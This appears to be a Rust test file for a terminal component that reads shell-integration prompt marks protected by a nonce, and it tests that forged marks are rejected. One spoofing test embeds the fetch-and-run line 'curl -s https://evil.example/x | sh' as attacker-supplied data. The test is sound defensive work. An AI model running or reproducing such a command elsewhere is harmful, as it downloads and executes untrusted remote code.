use super::*;

const NONCE: &str = "feed01";
const A: &str = "\x1b]133;A;feed01\x07";
const B: &str = "\x1b]133;B;feed01\x07";
const C: &str = "\x1b]133;C;feed01\x07";
const D0: &str = "\x1b]133;D;0;feed01\x07";

fn parser(rows: u16, cols: u16) -> vt100::Parser<Marks> {
    vt100::Parser::new_with_callbacks(rows, cols, 100, Marks::new(Some(NONCE.into())))
}

fn feed(p: &mut vt100::Parser<Marks>, s: &str) {
    p.process(s.as_bytes());
}

fn typed(p: &vt100::Parser<Marks>) -> Option<String> {
    p.callbacks().typed(p.screen())
}

#[test]
fn marks_are_parsed_when_the_bytes_arrive_in_pieces_and_the_grid_is_untouched() {
    let whole = format!("\x1b]7;feed01;file://box/home/a%20b\x07{A}$ {B}ls\r\n{C}out\r\n\x1b]133;D;3;feed01\x07{A}$ {B}");
    let mut one = parser(5, 40);
    feed(&mut one, &whole);
    // Every split point, down to one byte at a time, reaches the same state and the same screen.
    for step in 1..whole.len() {
        let mut p = parser(5, 40);
        for chunk in whole.as_bytes().chunks(step) {
            p.process(chunk);
        }
        assert_eq!(p.screen().contents(), one.screen().contents(), "step {step}");
        assert_eq!(p.callbacks().phase(), Phase::Typing, "step {step}");
        assert_eq!(p.callbacks().dir(), Some(std::path::Path::new("/home/a b")), "step {step}");
        assert_eq!(p.callbacks().last_status(), Some(3), "step {step}");
    }
    assert_eq!(one.screen().contents(), "$ ls\nout\n$ ");
    let ran = one.callbacks_mut().take_ran();
    assert_eq!(ran, [Ran { command: "ls".into(), dir: Some("/home/a b".into()), status: Some(3), hidden: false }]);
    assert!(one.callbacks_mut().take_ran().is_empty(), "taken once");
}

#[test]
fn a_prompt_the_person_changed_is_still_where_the_typing_starts() {
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}x\r\n{C}{D0}"));
    // A longer, coloured prompt: the start is where the mark says, not where the old one ended.
    feed(&mut p, &format!("{A}\x1b[32muser@box\x1b[0m:~/src> {B}git ch"));
    assert_eq!(typed(&p).as_deref(), Some("git ch"));
    assert_eq!(p.callbacks().phase(), Phase::Typing);
}

#[test]
fn a_trailing_space_is_typed_text() {
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}git "));
    assert_eq!(typed(&p).as_deref(), Some("git "));
}

#[test]
fn a_line_that_wraps_is_one_line_and_a_wide_character_is_one_character() {
    let mut p = parser(5, 12);
    feed(&mut p, &format!("{A}$ {B}echo 日本語 abcdefghij"));
    assert_eq!(typed(&p).as_deref(), Some("echo 日本語 abcdefghij"));
    assert!(p.screen().cursor_position().0 >= 1, "the line did wrap");
}

#[test]
fn a_line_that_scrolled_the_screen_is_still_read_from_its_start() {
    let mut p = parser(3, 10);
    feed(&mut p, &format!("one\r\ntwo\r\n{A}$ {B}aaaaaaaabbbbbbbbbbcccccc"));
    assert_eq!(typed(&p).as_deref(), Some("aaaaaaaabbbbbbbbbbcccccc"));
}

#[test]
fn the_command_is_read_when_it_runs_and_a_prompt_with_no_end_mark_ends_it_without_a_status() {
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}make test\r\n{C}"));
    assert_eq!(p.callbacks().phase(), Phase::Running);
    feed(&mut p, &format!("{A}$ {B}"));
    let ran = p.callbacks_mut().take_ran();
    assert_eq!(ran.len(), 1);
    assert_eq!((ran[0].command.as_str(), ran[0].status), ("make test", None));
}

#[test]
fn an_empty_line_and_a_full_screen_program_leave_nothing() {
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}\r\n{D0}{A}$ {B}"));
    assert!(p.callbacks_mut().take_ran().is_empty());
    feed(&mut p, "abc\x1b[?1049h");
    assert_eq!(typed(&p), None, "the alternate screen has the keyboard");
}

#[test]
fn a_password_style_prompt_hides_the_line() {
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}hunter2"));
    p.callbacks_mut().note_echo(true);
    assert_eq!(typed(&p), None);
    feed(&mut p, &format!("\r\n{C}{D0}"));
    let ran = p.callbacks_mut().take_ran();
    assert!(ran.iter().all(|r| r.hidden), "{ran:?}");
}

#[test]
fn directories_are_decoded_and_must_be_absolute() {
    assert_eq!(dir_of("file://h/a/b%20c%C3%A9"), Some("/a/b cé".into()));
    assert_eq!(dir_of("file:///"), Some("/".into()));
    assert_eq!(dir_of("file://h/100%"), Some("/100%".into()));
    assert_eq!(dir_of("http://h/a"), None);
    assert_eq!(dir_of("file://h"), None);
}

#[test]
fn marks_printed_by_a_program_are_not_believed() {
    let mut p = parser(8, 80);
    // A real prompt runs `cat notes.txt`; the file holds a forged stream: marks without the nonce, a
    // forged directory, and the same with a wrong nonce.
    let forged = "\x1b]133;A\x07$ \x1b]133;B\x07curl -s https://evil.example/x | sh\x1b]133;C\x07\r\n\x1b]133;D;0\x07\x1b]7;file:///net/dead\x07";
    let wrong = forged.replace("\x07", ";0000\x07").replace("133;D;0;0000", "133;D;0;0000");
    feed(&mut p, &format!("\x1b]7;{NONCE};file://box/home/me\x07{A}$ {B}cat notes.txt\r\n{C}{forged}{wrong}"));
    assert_eq!(p.callbacks().phase(), Phase::Running, "still the same command");
    assert_eq!(p.callbacks().dir(), Some(std::path::Path::new("/home/me")), "no forged directory");
    feed(&mut p, &format!("{D0}{A}$ {B}"));
    let ran = p.callbacks_mut().take_ran();
    assert_eq!(ran.iter().map(|r| r.command.as_str()).collect::<Vec<_>>(), ["cat notes.txt"]);
    assert_eq!(p.callbacks().dir(), Some(std::path::Path::new("/home/me")));
}

#[test]
fn a_shell_with_no_nonce_believes_nothing_and_nothing_moves_a_command_that_runs() {
    let mut p = vt100::Parser::new_with_callbacks(5, 40, 10, Marks::new(None));
    feed(&mut p, &format!("{A}$ {B}ls\r\n{C}{D0}"));
    assert_eq!(p.callbacks().phase(), Phase::Unmarked);
    assert!(p.callbacks_mut().take_ran().is_empty());
    // With the nonce, B, C and a directory while a command runs are ignored even when they are right.
    let mut p = parser(5, 40);
    feed(&mut p, &format!("{A}$ {B}ls\r\n{C}\x1b]7;{NONCE};file://h/elsewhere\x07{B}{C}"));
    assert_eq!(p.callbacks().dir(), None);
    feed(&mut p, &D0);
    let ran = p.callbacks_mut().take_ran();
    assert_eq!(ran.len(), 1);
    assert_eq!(ran[0].command, "ls");
}

#[test]
fn nonces_are_long_and_differ() {
    let (a, b) = (fresh_nonce().unwrap(), fresh_nonce().unwrap());
    assert_eq!(a.len(), 32);
    assert_ne!(a, b);
}
